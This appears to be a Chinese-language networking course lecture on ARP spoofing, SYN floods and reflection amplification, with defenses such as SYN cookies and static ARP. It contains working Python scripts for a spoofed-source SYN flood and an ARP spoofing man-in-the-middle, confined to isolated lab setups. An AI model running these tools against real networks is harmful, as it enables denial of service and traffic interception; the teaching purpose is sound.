# 第 43 讲：网络攻击原理与防御

**实践目标：在一个隔离的网络命名空间里，亲手用伪造源地址的 SYN 洪水把一个服务「打到连不上」，再打开 SYN cookies 让它恢复；在 Docker 实验网里做一次 ARP 欺骗，看受害者的流量怎么被引到攻击者那里，再用静态 ARP 挡住。**

**核心问题：攻击者没有拿到任何密码，为什么也能让服务瘫痪、能偷看别人的流量？** 答案几乎总是同一个：协议在某一步「无条件相信了对方说的话」。

### 使用场景

- **为防御做准备**：知道攻击怎么发生，才能设计告警规则、选对防护手段（第 44 讲会把这里的攻击变成检测规则）
- **排查「看起来像故障」的攻击**：服务突然连不上、某个网段网络时断时续、DNS 解析到奇怪的地址，背后可能就是本讲的某种攻击
- **评估云上和 AI 推理服务的暴露面**：对外的推理 API 是 DDoS 的常见目标，而且每次请求的计算成本远高于普通网页

### 交互流程

先看三种最典型的攻击各自利用了哪一步的「轻信」：

**1. ARP 欺骗（中间人）**

1. 受害者要发包给网关，先查 ARP 缓存：网关 IP 对应哪个 MAC？
2. 攻击者在同一个局域网里，不停发送 ARP **应答**：「网关 IP 在我的 MAC 上」。ARP 没有任何验证，而且大多数系统会接受自己没请求过的应答
3. 受害者更新缓存，此后发往网关的帧全部送到攻击者那里
4. 攻击者打开 IP 转发再把包转给真网关 → 受害者毫无察觉，流量却都经过了攻击者（中间人）；不转发 → 受害者断网（拒绝服务）

**2. SYN 洪水**

1. 正常握手：客户端 SYN → 服务器回 SYN-ACK，并在「半连接队列」里记下这个连接 → 客户端 ACK → 移入「全连接队列」等待程序 accept（第 34 讲）
2. 攻击者伪造大量不存在的源地址发 SYN。服务器的 SYN-ACK 发出去石沉大海，每个半连接都要等几十秒的重传超时才清掉
3. 半连接队列很快被塞满，新来的正常 SYN 被直接丢弃 → 正常用户连不上

**3. 反射放大 DDoS**

1. 攻击者把源地址伪造成受害者的 IP，向公网上大量开放的 UDP 服务（DNS、NTP、memcached、SSDP 等）发一个很小的请求
2. 这些服务把一个大得多的回答发给「源地址」——也就是受害者
3. 请求和回答的大小之比叫**放大倍数**。DNS 能到几十倍，老版本 NTP 的 monlist 命令曾达到几百倍，memcached 甚至上万倍。几台机器就能打出几百 Gbps 的流量

三者的共同点：**UDP 和 ARP 都没有握手，源地址可以随便填；TCP 的握手在完成之前，服务器就已经为对方付出了内存。**

### 关键机制

**按层次看常见攻击与对策**

| 层次 | 攻击 | 利用了什么 | 主要对策 |
| --- | --- | --- | --- |
| 二层 | ARP 欺骗、MAC 泛洪、伪 DHCP 服务器 | ARP / DHCP 没有认证；交换机 MAC 表有限 | 交换机的动态 ARP 检测（DAI）、DHCP Snooping、端口安全；关键主机静态 ARP；802.1X 接入认证 |
| 三层 | IP 源地址伪造、BGP 路由劫持（第 20 讲） | 路由器默认不检查源地址；BGP 默认相信邻居 | 运营商入口过滤（BCP 38）、uRPF、RPKI 签名校验路由来源 |
| 四层 | SYN 洪水、UDP 洪水、反射放大 | 握手前就分配资源；UDP 无握手 | SYN cookies、限速、上游清洗；关闭或限制对公网开放的 UDP 服务 |
| 七层 | HTTP 洪水、慢速攻击（Slowloris）、昂贵 API 滥用 | 每个请求都看起来合法 | 限流（按 IP / 令牌）、超时、WAF、验证码；AI API 按 token 计量限额 |
| 应用协议 | DNS 欺骗、邮件伪造、中间人降级 | 协议默认不验证身份 | DNSSEC、DMARC（第 42 讲）、TLS + 证书校验（第 35 讲）、HSTS |

- **SYN cookies 的原理**：服务器不在队列里记录半连接，而是把连接的关键信息（地址端口、时间、MSS 档位）加密算成一个数，当作 SYN-ACK 的初始序号发出去。真实客户端回 ACK 时会带上「这个数 + 1」，服务器重新算一遍就能验证并直接建立连接。伪造源地址的攻击者收不到 SYN-ACK，也就造不出合法的 ACK。代价是丢失部分 TCP 选项（如窗口缩放的精确值），所以 Linux 默认只在队列满时才启用（`tcp_syncookies = 1`）
- **为什么反射放大能被根治却一直存在**：只要所有运营商都在入口丢弃源地址不属于自己客户的包（BCP 38），伪造就不可能成功。但这需要全世界的网络都配合，至今仍有大量网络没有做
- **DDoS 防御的现实**：几百 Gbps 的流量在到达你的服务器之前就已经挤满了你的上行链路，本机怎么配置都没用。只能靠上游：运营商清洗、CDN 和 Anycast 把流量分散到全球节点（第 27 讲）吸收掉
- **中间人为什么拿 HTTPS 没办法**：攻击者能拿到流量，但没有服务器证书的私钥，伪造的证书过不了校验（第 35 讲）。所以中间人攻击要么想办法让用户忽略证书警告，要么去攻击还在用明文的协议（HTTP、DNS、未加密的内部服务）

### 动手实践

**第一步：在隔离命名空间里做 SYN 洪水实验**。`unshare -n` 会创建一个全新的、只有一个 lo 网卡的网络命名空间，实验里的伪造包、防火墙规则、内核参数改动都只存在于这个命名空间里，程序退出即消失，不会影响你的机器。存为 `synflood_lab.py`：

```python
# SYN 洪水与 SYN cookies：在一个隔离的网络命名空间里，对本机一个监听端口发大量「伪造源地址」的 SYN，
# 看半连接队列被塞满后正常用户还能不能连上，再打开 SYN cookies 对比。
# 用法（需要 root）：unshare -n python3 synflood_lab.py      ← unshare -n 保证只影响这个隔离的命名空间
import fcntl, os, random, socket, struct, threading, time

def lo_up():                                             # 隔离的命名空间里连 lo 都是关着的，先把它打开
    s = socket.socket(); ifr = struct.pack("16sH", b"lo", 0)
    flags = struct.unpack("16sH", fcntl.ioctl(s, 0x8913, ifr))[1]          # SIOCGIFFLAGS
    fcntl.ioctl(s, 0x8914, struct.pack("16sH", b"lo", flags | 1))         # SIOCSIFFLAGS: IFF_UP
    # 伪造的源地址用 127.88.x.x（路由能走 lo），再让防火墙把发往它们的 SYN-ACK 全扔掉：
    # 这就模拟了「攻击者伪造了不存在的地址，服务器的回应石沉大海」
    os.system("nft add table inet lab && nft 'add chain inet lab out { type filter hook output priority 0; }' "
              "&& nft add rule inet lab out ip daddr 127.88.0.0/16 drop")

def checksum(b):
    if len(b) % 2: b += b"\0"
    s = sum(struct.unpack(f"!{len(b)//2}H", b)); s = (s >> 16) + (s & 0xFFFF); s += s >> 16
    return ~s & 0xFFFF

def syn(src, dst, sport, dport):                         # 手工拼一个 IP 头 + TCP SYN
    tcp = struct.pack("!HHIIBBHHH", sport, dport, random.getrandbits(32), 0, 5 << 4, 0x02, 65535, 0, 0)
    pseudo = socket.inet_aton(src) + socket.inet_aton(dst) + struct.pack("!BBH", 0, 6, len(tcp))
    tcp = tcp[:16] + struct.pack("!H", checksum(pseudo + tcp)) + tcp[18:]
    ip = struct.pack("!BBHHHBBH4s4s", 0x45, 0, 20 + len(tcp), 0, 0, 64, 6, 0, socket.inet_aton(src), socket.inet_aton(dst))
    return ip + tcp

def syn_recv_count():                                    # /proc/net/tcp 里状态 03 = SYN_RECV（半连接）
    return sum(1 for l in open("/proc/net/tcp").readlines()[1:] if l.split()[3] == "03")

def netstat(key):
    lines = [l.split() for l in open("/proc/net/netstat") if l.startswith("TcpExt")]
    return int(dict(zip(lines[0], lines[1]))[key])

def legit_connect():                                     # 正常用户：2 秒内能不能完成三次握手
    c = socket.socket(); c.settimeout(2); t = time.perf_counter()
    try:
        c.connect(("127.0.0.1", 8080)); return f"成功，用时 {(time.perf_counter() - t) * 1000:.1f} ms"
    except OSError as e:
        return f"失败（{e.__class__.__name__}）"
    finally:
        c.close()

def round_(cookies):
    open("/proc/sys/net/ipv4/tcp_syncookies", "w").write(str(cookies))
    srv = socket.socket(); srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    srv.bind(("127.0.0.1", 8080)); srv.listen(16)        # backlog 只有 16，模拟一个小服务
    raw = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_RAW)
    stop = time.time() + 3
    def flood():
        while time.time() < stop:                        # 伪造源地址：SYN-ACK 发不回去，半连接一直挂着
            src = f"127.88.{random.randint(0, 255)}.{random.randint(1, 254)}"
            raw.sendto(syn(src, "127.0.0.1", random.randint(1024, 65535), 8080), ("127.0.0.1", 0))
    before = netstat("SyncookiesSent"), netstat("ListenDrops")
    th = threading.Thread(target=flood); th.start(); time.sleep(1)
    print(f"\n== SYN cookies {'开' if cookies else '关'} ==")
    print("洪水进行中，半连接（SYN_RECV）数：", syn_recv_count())
    print("正常用户连接：", legit_connect())
    th.join()
    print(f"期间内核发出 SYN cookie {netstat('SyncookiesSent') - before[0]} 次，监听队列丢弃 {netstat('ListenDrops') - before[1]} 次")
    srv.close(); time.sleep(0.5)

lo_up()
round_(0)
round_(1)
```

```bash
sudo unshare -n python3 synflood_lab.py
```

我在本机实测的输出：

```text
== SYN cookies 关 ==
洪水进行中，半连接（SYN_RECV）数： 17
正常用户连接： 失败（TimeoutError）
期间内核发出 SYN cookie 0 次，监听队列丢弃 461404 次

== SYN cookies 开 ==
洪水进行中，半连接（SYN_RECV）数： 17
正常用户连接： 成功，用时 0.2 ms
期间内核发出 SYN cookie 428805 次，监听队列丢弃 0 次
```

读法：半连接数停在 17（backlog 16 加 1）就是队列满了。关掉 SYN cookies 时，后面四十多万个 SYN 全被丢弃，正常用户也在其中；打开后，队列满了内核就改用 cookie 回应，一个也不丢，正常用户 0.2 ms 就连上了。

**第二步：在 Docker 实验网里做 ARP 欺骗**（需要 Docker，我只检查了语法，没有在本机实测）。使用第五部分的实验底座，在 pc-a 所在的 lan-a 里放一台「攻击者」。存为 `arp_spoof.py`：

```python
# ARP 欺骗演示：不停地告诉受害者「网关的 IP 在我这块网卡上」。只在你自己搭的隔离实验网络里运行！
# 用法：python3 arp_spoof.py <网卡> <网关IP> <受害者IP> <受害者MAC> [秒数]
import socket, struct, sys, time

iface, gw_ip, victim_ip, victim_mac = sys.argv[1:5]
seconds = int(sys.argv[5]) if len(sys.argv) > 5 else 60
s = socket.socket(socket.AF_PACKET, socket.SOCK_RAW)     # 直接收发以太网帧，绕过 IP 协议栈
s.bind((iface, 0))
my_mac = s.getsockname()[4]
vm = bytes.fromhex(victim_mac.replace(":", ""))
arp = struct.pack("!HHBBH", 1, 0x0800, 6, 4, 2)          # 以太网 / IPv4 / 长度 6 和 4 / 操作码 2 = 应答
arp += my_mac + socket.inet_aton(gw_ip)                  # 「网关 IP 的 MAC 是我」——这一句就是谎言
arp += vm + socket.inet_aton(victim_ip)
frame = vm + my_mac + b"\x08\x06" + arp                  # 以太网头：发给受害者，类型 0x0806 = ARP
print(f"每秒向 {victim_ip} 宣称 {gw_ip} 在 {my_mac.hex(':')}，持续 {seconds} 秒")
for _ in range(seconds):                                 # 要不停地发：受害者的 ARP 缓存会过期，真网关也会回应
    s.send(frame); time.sleep(1)
```

```bash
# 1. 放一台攻击者进 lan-a，并把脚本拷进去
docker run -d --name evil --hostname evil --network lan-a --ip 192.168.10.66 \
  --cap-add NET_ADMIN --cap-add NET_RAW netlab sleep infinity
docker cp arp_spoof.py evil:/root/
VMAC=$(docker exec pc-a cat /sys/class/net/eth0/address)

# 2. 欺骗前：pc-a 记录的网关 MAC，以及正常的上网
docker exec pc-a ping -c 1 203.0.113.100 >/dev/null && docker exec pc-a ip neigh show 192.168.10.254

# 3. 开始欺骗（攻击者先不转发）：pc-a 的网关 MAC 变成了 evil 的，上网中断
docker exec -d evil python3 /root/arp_spoof.py eth0 192.168.10.254 192.168.10.100 $VMAC 120
sleep 3; docker exec pc-a ip neigh show 192.168.10.254
docker exec pc-a ping -c 3 -W 1 203.0.113.100            # 不通：拒绝服务

# 4. 攻击者打开转发：pc-a 又能上网了，但所有流量都经过 evil（中间人）
docker exec evil sysctl -w net.ipv4.ip_forward=1 net.ipv4.conf.all.send_redirects=0
docker exec -d pc-a ping -c 20 203.0.113.100
docker exec evil tcpdump -i eth0 -nn -c 6 icmp              # 在攻击者上看到了 pc-a 的 ping
docker exec pc-a traceroute -n -m 3 203.0.113.100           # 第一跳变成了 192.168.10.66

# 5. 防御：在 pc-a 上把网关写成静态 ARP，欺骗立刻失效
GWMAC=$(docker exec gw-a cat /sys/class/net/eth1/address)
docker exec pc-a ip neigh replace 192.168.10.254 lladdr $GWMAC nud permanent dev eth0
docker exec pc-a ip neigh show 192.168.10.254              # PERMANENT，不再被应答改写

# 结束后清理
docker rm -f evil; docker exec pc-a ip neigh del 192.168.10.254 dev eth0
```

同时在 pc-a 上抓包 `docker exec pc-a tcpdump -i eth0 -nn -w /tmp/arp.pcap arp`，第 44 讲会用自己写的检测器分析这个文件。

**第三步：算一算放大倍数**（只查询，不攻击）

```bash
dig example.com TXT +dnssec +bufsize=4096 | grep -E "MSG SIZE"     # 回答的字节数
# 查询本身大约 40–60 字节。放大倍数 = 回答大小 / 查询大小
```

思考：如果一台开放的递归 DNS 服务器愿意回答任何人的查询，攻击者伪造源地址后，它就成了攻击别人的帮凶。这就是为什么你自己部署 DNS 或 NTP 服务时，必须只对自己的网段开放。

**完成标准**

- [ ] SYN 洪水实验复现了「关 cookie 连不上、开 cookie 连得上」，并能解释 SYN\_RECV 为什么停在 17
- [ ] （Docker）在 ARP 欺骗中先后观察到断网和中间人两种效果，并用静态 ARP 挡住
- [ ] 能对照「按层次看攻击」表，为每一层说出一种在前面讲次里学过的防御手段

### 自测题

1. SYN cookies 这么有效，为什么 Linux 不一直开着，而是队列满了才用？
2. 公司内网里一台员工电脑做 ARP 欺骗，交换机层面可以怎么防？为什么「给每台电脑配静态 ARP」不现实？
3. 你的推理 API 被每秒几十万个请求打瘫，这些请求都带合法的 API Key（被盗的）。上面哪一层的对策有用？

**参考答案**

1. cookie 能编码的信息有限，窗口缩放、SACK 等 TCP 选项的协商结果会丢失或被简化，影响性能；而且验证需要额外计算。所以只作为队列满时的应急手段。
2. 交换机开启 DHCP Snooping 记录「哪个端口拿到了哪个 IP」，再用动态 ARP 检测（DAI）丢弃与记录不符的 ARP 包；还可以用 802.1X 做接入认证。静态 ARP 要在每台电脑上为每个需要通信的地址写死，设备一换就失效，只适合保护网关这类少数关键地址。
3. 四层的 SYN cookies、源地址过滤都没用，因为每个连接都是真实完整的。需要七层手段：按 Key 和来源限流、按 token 计量限额、异常检测后吊销被盗的 Key，并借助上游的 WAF / CDN 分担。

---

[← 第 42 讲](../part08-protocols-deep-dive/lecture-42.md) · [第九部分：安全攻防、内核与可编程网络](README.md) · [返回目录](../../README.md) · [本讲实验脚本](../../labs/l43/) · [第 44 讲 →](lecture-44.md)
